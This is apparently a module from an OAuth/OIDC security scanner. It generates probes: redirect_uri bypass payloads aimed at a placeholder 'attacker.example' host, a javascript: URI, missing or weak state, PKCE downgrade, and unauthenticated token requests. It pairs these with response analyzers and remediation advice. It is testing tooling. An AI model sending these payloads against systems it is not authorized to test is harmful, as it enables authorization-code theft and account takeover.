"""OAuth 2.0 / OIDC attacks.

Every attack is expressed as a probe: a URL to visit or a request to
send. The orchestrator sends them and analyzes responses.
"""
from __future__ import annotations

import base64
import hashlib
import os
import secrets
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import parse_qs, urlencode, urlparse


ATTACKER_HOST = "attacker.example"


@dataclass
class OAuthProbe:
    attack: str
    description: str
    url: str
    method: str = "GET"
    headers: dict[str, str] = field(default_factory=dict)
    data: dict[str, str] = field(default_factory=dict)
    severity_hint: str = "HIGH"
    remediation: str = ""


# ---------------------------------------------------------------------------
# redirect_uri validation bypasses
# ---------------------------------------------------------------------------

def redirect_uri_variants(legit_redirect: str) -> list[tuple[str, str]]:
    """Return (label, malicious_redirect_uri) pairs to test.

    Each pair tests a specific validator flaw class documented in
    real-world OAuth CVEs.
    """
    if not legit_redirect:
        return []
    p = urlparse(legit_redirect)
    host = p.netloc
    scheme = p.scheme

    variants: list[tuple[str, str]] = [
        # 1. Suffix confusion
        ("suffix_confusion",
         f"{scheme}://{host}.{ATTACKER_HOST}/callback"),
        # 2. Prefix confusion
        ("prefix_confusion",
         f"{scheme}://{ATTACKER_HOST}.{host}/callback"),
        # 3. Fragment userinfo trick (@)
        ("fragment_userinfo",
         f"{scheme}://{host}@{ATTACKER_HOST}/callback"),
        # 4. Path traversal
        ("path_traversal",
         f"{scheme}://{host}/../../callback"),
        # 5. Open redirect chain (needs known redirector on legit host)
        ("open_redirect_chain",
         f"{scheme}://{host}/redirect?url=https://{ATTACKER_HOST}/"),
        # 6. Scheme downgrade
        ("scheme_downgrade",
         f"http://{host}{p.path or '/callback'}"),
        # 7. Non-http scheme (mobile deep-link abuse)
        ("javascript_scheme",
         "javascript:alert(document.domain)"),
        # 8. Protocol-relative
        ("protocol_relative",
         f"//{ATTACKER_HOST}/callback"),
        # 9. Unicode homograph
        ("unicode_homograph",
         legit_redirect.replace("a", "\u0430")),  # cyrillic a
        # 10. URL-encoded slash
        ("url_encoded_slash",
         f"{scheme}://{host}%2F@{ATTACKER_HOST}/callback"),
        # 11. IP direct
        ("ip_direct",
         f"{scheme}://127.0.0.1{p.path or '/callback'}"),
        # 12. Port confusion
        ("port_confusion",
         f"{scheme}://{host}:80@{ATTACKER_HOST}/callback"),
        # 13. Null byte
        ("null_byte",
         f"{scheme}://{host}%00.{ATTACKER_HOST}/callback"),
        # 14. Fragment stripping
        ("fragment_target",
         f"{scheme}://{host}/callback#@{ATTACKER_HOST}"),
        # 15. Extra query param
        ("extra_query",
         f"{scheme}://{host}/callback?redirect_to={ATTACKER_HOST}"),
    ]
    return variants


def build_redirect_probes(
    authorize_url: str, client_id: str, legit_redirect: str,
) -> list[OAuthProbe]:
    probes: list[OAuthProbe] = []
    for label, mal_uri in redirect_uri_variants(legit_redirect):
        params = {
            "response_type": "code",
            "client_id": client_id,
            "redirect_uri": mal_uri,
            "state": secrets.token_urlsafe(16),
            "scope": "openid profile email",
        }
        url = authorize_url + ("&" if "?" in authorize_url else "?") + urlencode(params)
        probes.append(OAuthProbe(
            attack=f"redirect_uri_{label}",
            description=(
                f"Test redirect_uri bypass class '{label}' with malicious "
                f"target: {mal_uri}"
            ),
            url=url,
            severity_hint="CRITICAL" if label in (
                "suffix_confusion", "fragment_userinfo", "javascript_scheme",
                "null_byte", "protocol_relative",
            ) else "HIGH",
            remediation=(
                "Validate redirect_uri with exact-string equality against "
                "the client's registered URI. Never use substring, prefix, "
                "suffix, or pattern matching."
            ),
        ))
    return probes


# ---------------------------------------------------------------------------
# state parameter tests
# ---------------------------------------------------------------------------

def build_state_probes(
    authorize_url: str, client_id: str, legit_redirect: str,
) -> list[OAuthProbe]:
    probes: list[OAuthProbe] = []
    base_params = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": legit_redirect,
        "scope": "openid profile email",
    }
    # 1. Missing state
    p = dict(base_params)
    probes.append(OAuthProbe(
        attack="state_missing",
        description="Omit state parameter entirely. If the callback still succeeds and creates a session, the flow is vulnerable to login CSRF.",
        url=authorize_url + ("&" if "?" in authorize_url else "?") + urlencode(p),
        severity_hint="HIGH",
        remediation="Require and validate state on the callback; reject flows without matching state.",
    ))
    # 2. Empty state
    p = dict(base_params); p["state"] = ""
    probes.append(OAuthProbe(
        attack="state_empty",
        description="Empty state string — some servers accept it as if unset.",
        url=authorize_url + ("&" if "?" in authorize_url else "?") + urlencode(p),
        severity_hint="HIGH",
    ))
    # 3. Predictable state (sequential)
    p = dict(base_params); p["state"] = "1"
    probes.append(OAuthProbe(
        attack="state_predictable",
        description="Trivial state '1' — server should either reject weak state OR bind state to session, making guess-based CSRF impossible.",
        url=authorize_url + ("&" if "?" in authorize_url else "?") + urlencode(p),
        severity_hint="MEDIUM",
    ))
    return probes


# ---------------------------------------------------------------------------
# PKCE tests
# ---------------------------------------------------------------------------

def build_pkce_probes(
    authorize_url: str, token_url: str, client_id: str, legit_redirect: str,
    supported_methods: list[str],
) -> list[OAuthProbe]:
    probes: list[OAuthProbe] = []
    verifier = secrets.token_urlsafe(64)[:96]

    # 1. PKCE downgrade to plain (if S256 is advertised)
    if "S256" in supported_methods:
        p = {
            "response_type": "code",
            "client_id": client_id,
            "redirect_uri": legit_redirect,
            "state": secrets.token_urlsafe(16),
            "scope": "openid",
            "code_challenge": verifier,
            "code_challenge_method": "plain",
        }
        probes.append(OAuthProbe(
            attack="pkce_downgrade_plain",
            description="Request PKCE 'plain' when the server advertises S256. Downgrade allows an attacker to reuse an intercepted challenge as the verifier.",
            url=authorize_url + ("&" if "?" in authorize_url else "?") + urlencode(p),
            severity_hint="HIGH",
            remediation="Reject PKCE plain if S256 is advertised. Enforce S256 for all public clients.",
        ))

    # 2. PKCE missing
    p = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": legit_redirect,
        "state": secrets.token_urlsafe(16),
        "scope": "openid",
    }
    probes.append(OAuthProbe(
        attack="pkce_missing",
        description="Omit code_challenge entirely for a public client. If accepted, code interception attacks become viable.",
        url=authorize_url + ("&" if "?" in authorize_url else "?") + urlencode(p),
        severity_hint="HIGH",
        remediation="Require PKCE for all public (non-confidential) clients.",
    ))
    return probes


# ---------------------------------------------------------------------------
# id_token claim validation gaps (delegates to wraith for signature attacks)
# ---------------------------------------------------------------------------

def build_id_token_probes(
    token_url: str, client_id: str,
) -> list[OAuthProbe]:
    """These probes are limited — full id_token validation testing requires
    a valid authorization code + client credential. We surface the token
    endpoint's own defenses instead."""
    probes: list[OAuthProbe] = []
    probes.append(OAuthProbe(
        attack="token_endpoint_no_client_auth",
        description="Attempt code-for-token exchange without any client credential. Confidential clients require client_secret; if absent, private-client rules aren't enforced.",
        url=token_url, method="POST",
        data={
            "grant_type": "authorization_code",
            "code": "phantom-fake-code",
            "client_id": client_id,
            "redirect_uri": f"https://{ATTACKER_HOST}/cb",
        },
        severity_hint="HIGH",
        remediation="Enforce client authentication on confidential clients — client_secret_basic, client_secret_post, or private_key_jwt.",
    ))
    return probes


# ---------------------------------------------------------------------------
# Analyzers
# ---------------------------------------------------------------------------

def analyze_response(probe: OAuthProbe, status: int, body: str,
                      location: str) -> tuple[bool, str]:
    """Return (is_vulnerable, evidence_note)."""
    # For redirect probes, the tell is a 302 Location containing the
    # attacker host / attacker-controlled URI.
    if probe.attack.startswith("redirect_uri_"):
        if 300 <= status < 400 and location and ATTACKER_HOST in location:
            return True, f"302 Location={location[:200]} contains attacker host"
        if status == 200 and ATTACKER_HOST in body[:2000]:
            return True, "attacker host echoed in body"
        return False, ""

    # State probes: if the server 302s to the callback with a code
    # (missing state accepted), it's vulnerable.
    if probe.attack.startswith("state_"):
        if 300 <= status < 400 and "code=" in (location or ""):
            return True, f"authorization code returned despite {probe.attack}"
        return False, ""

    # PKCE probes: same idea — 302 with code = accepted
    if probe.attack.startswith("pkce_"):
        if 300 <= status < 400 and "code=" in (location or ""):
            return True, f"authorization flow accepted with {probe.attack}"
        return False, ""

    # Token endpoint
    if probe.attack == "token_endpoint_no_client_auth":
        # Server should return invalid_client or invalid_grant
        if status == 200 and "access_token" in body:
            return True, "access_token returned without client auth"
        return False, ""

    return False, ""
